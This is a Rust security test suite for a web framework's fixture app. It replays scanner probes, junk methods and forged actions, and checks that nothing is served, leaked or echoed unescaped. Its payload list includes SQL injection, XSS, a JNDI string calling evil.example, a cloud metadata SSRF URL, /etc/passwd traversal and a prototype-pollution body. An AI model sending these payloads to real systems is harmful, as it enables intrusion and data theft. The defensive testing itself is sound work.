//! Real attack traffic against the fixture app: the probes scanners sent to six production
//! servers (see `attack-corpus.txt`), injection payloads, junk methods and forged actions.
//!
//! None may be served, crash the server or echo a payload unescaped, and every answer carries the
//! security headers.

#![allow(clippy::unwrap_used, clippy::expect_used)] // Integration tests: panics are failures.

use coldforge::axum::body::{Body, to_bytes};
use coldforge::axum::http::{HeaderMap, Method, Request, StatusCode};
use coldforge_pipeline_tests::AppState;
use tower::ServiceExt;

const CORPUS: &str = include_str!("attack-corpus.txt");

/// What a probe must never get back: file contents, secrets, stack traces.
const LEAKS: &[&str] = &[
    "root:x:0:",
    "[core]",
    "[extensions]",
    "PRIVATE KEY",
    "COLDFORGE_SECRET",
    "DB_PASSWORD",
    "[package]",
    "panicked at",
    "RUST_BACKTRACE",
    // `public/hello.txt`: a traversal trick must not reach a real file either.
    "Coldforge public asset",
];

async fn send(request: Request<Body>) -> (StatusCode, HeaderMap, String) {
    let app = coldforge_pipeline_tests::router().with_state(AppState::new());
    let response = app.oneshot(request).await.unwrap();
    let status = response.status();
    let headers = response.headers().clone();
    let body = to_bytes(response.into_body(), 1 << 20).await.unwrap();
    (status, headers, String::from_utf8_lossy(&body).into_owned())
}

fn assert_hardened(what: &str, headers: &HeaderMap, body: &str) {
    assert_eq!(
        headers.get("x-content-type-options").map(|v| v.as_bytes()),
        Some(&b"nosniff"[..]),
        "{what}: no nosniff"
    );
    assert_eq!(
        headers.get("x-frame-options").map(|v| v.as_bytes()),
        Some(&b"DENY"[..]),
        "{what}: no X-Frame-Options"
    );
    for leak in LEAKS {
        assert!(!body.contains(leak), "{what} leaked {leak:?}: {body}");
    }
}

fn corpus() -> impl Iterator<Item = &'static str> {
    CORPUS
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty() && !line.starts_with('#'))
}

#[test]
fn the_corpus_is_the_real_one() {
    let paths: Vec<_> = corpus().collect();
    assert!(paths.len() >= 300, "{}", paths.len());
    for expected in ["/.env", "/.git/config", "/wp-login.php", "/actuator/env"] {
        assert!(paths.contains(&expected), "{expected} missing");
    }
}

#[tokio::test]
async fn no_probe_from_production_logs_is_served() {
    let mut checked = 0;
    for path in corpus() {
        for method in [Method::GET, Method::HEAD, Method::POST] {
            // A path `http` cannot even parse never reaches the app: hyper answers 400.
            let Ok(request) = Request::builder()
                .method(method.clone())
                .uri(path)
                .body(Body::empty())
            else {
                continue;
            };
            let (status, headers, body) = send(request).await;
            let what = format!("{method} {path}");
            assert!(
                matches!(
                    status,
                    StatusCode::NOT_FOUND
                        | StatusCode::BAD_REQUEST
                        | StatusCode::METHOD_NOT_ALLOWED
                ),
                "{what} answered {status}: {body}"
            );
            assert_hardened(&what, &headers, &body);
            checked += 1;
        }
    }
    assert!(checked >= 900, "only {checked} requests were checked");
}

#[tokio::test]
async fn injection_payloads_are_escaped_where_they_are_echoed() {
    // The kinds seen in query strings in the logs: SQL injection, XSS, template and JNDI
    // injection, SSRF targets, traversal.
    let payloads = [
        "' OR '1'='1",
        "1 UNION SELECT username, password FROM users--",
        "1; WAITFOR DELAY '0:0:5'--",
        "\"><script>alert(document.cookie)</script>",
        "<svg/onload=alert(1)>",
        "javascript:alert(1)",
        "{{7*7}}${7*7}<%= 7*7 %>",
        "${jndi:ldap://evil.example/a}",
        "http://169.254.169.254/latest/meta-data/",
        "../../../../etc/passwd",
        "\u{0}\u{1b}[31m",
    ];
    for payload in payloads {
        let query: String = coldforge::axum::http::uri::PathAndQuery::try_from(format!(
            "/search?q={}",
            percent_encode(payload)
        ))
        .unwrap()
        .to_string();
        let (status, headers, body) = send(Request::get(&query).body(Body::empty()).unwrap()).await;
        assert!(status.is_success(), "{payload:?}: {status}");
        assert_hardened(payload, &headers, &body);
        if payload.contains(['<', '>', '"']) {
            assert!(
                !body.contains(payload),
                "{payload:?} came back unescaped: {body}"
            );
        }
        assert!(!body.contains("<script>alert"), "{body}");
        assert!(!body.contains("<svg/onload"), "{body}");
    }
}

fn percent_encode(text: &str) -> String {
    text.bytes()
        .map(|byte| match byte {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                (byte as char).to_string()
            }
            _ => format!("%{byte:02X}"),
        })
        .collect()
}

#[tokio::test]
async fn junk_and_unexpected_methods_are_refused() {
    for method in [
        "PROPFIND", "PXMH", "TRACE", "TRACK", "DEBUG", "PUT", "DELETE", "PATCH",
    ] {
        let method = Method::from_bytes(method.as_bytes()).unwrap();
        for path in ["/guestbook", "/search", "/hello.txt", "/"] {
            let request = Request::builder()
                .method(method.clone())
                .uri(path)
                .body(Body::empty())
                .unwrap();
            let (status, headers, body) = send(request).await;
            let what = format!("{method} {path}");
            assert!(
                status == StatusCode::METHOD_NOT_ALLOWED || status == StatusCode::NOT_FOUND,
                "{what} answered {status}"
            );
            assert_hardened(&what, &headers, &body);
        }
    }
}

#[tokio::test]
async fn forged_and_unknown_actions_are_refused() {
    // The React2Shell probes posted a server-action payload to `/`. The Coldforge equivalent:
    // a made-up action, and a real one without a token or from another site.
    let forged = [
        Request::post("/")
            .header("next-action", "x")
            .header("content-type", "text/plain;charset=UTF-8")
            .body(Body::from(r#"[{"then":"$1:__proto__:then"}]"#))
            .unwrap(),
        Request::post("/_cf/action/0000000000000000")
            .header("content-type", "application/x-www-form-urlencoded")
            .body(Body::from("name=x"))
            .unwrap(),
        Request::post("/_cf/action/..%2f..%2fetc%2fpasswd")
            .body(Body::empty())
            .unwrap(),
    ];
    for request in forged {
        let what = format!("POST {}", request.uri());
        let (status, headers, body) = send(request).await;
        assert!(
            matches!(
                status,
                StatusCode::NOT_FOUND | StatusCode::METHOD_NOT_ALLOWED | StatusCode::BAD_REQUEST
            ),
            "{what} answered {status}: {body}"
        );
        assert_hardened(&what, &headers, &body);
    }
}

#[tokio::test]
async fn a_page_can_allow_its_own_inline_script_with_the_nonce() {
    let (status, headers, body) = send(Request::get("/nonce").body(Body::empty()).unwrap()).await;
    assert_eq!(status, StatusCode::OK);
    let nonce = body
        .split("nonce=\"")
        .nth(1)
        .and_then(|rest| rest.split('"').next())
        .expect("no nonce on the script");
    let policy = headers["content-security-policy"].to_str().unwrap();
    assert!(policy.contains(&format!("'nonce-{nonce}'")), "{policy}");
}

#[tokio::test]
async fn pages_carry_a_strict_content_security_policy() {
    let (status, headers, _) = send(Request::get("/guestbook").body(Body::empty()).unwrap()).await;
    assert_eq!(status, StatusCode::OK);
    let policy = headers
        .get("content-security-policy")
        .expect("no policy on a page")
        .to_str()
        .unwrap();
    for directive in [
        "default-src 'self'",
        "object-src 'none'",
        "base-uri 'none'",
        "frame-ancestors 'none'",
        "form-action 'self'",
    ] {
        assert!(policy.contains(directive), "{directive}: {policy}");
    }
}
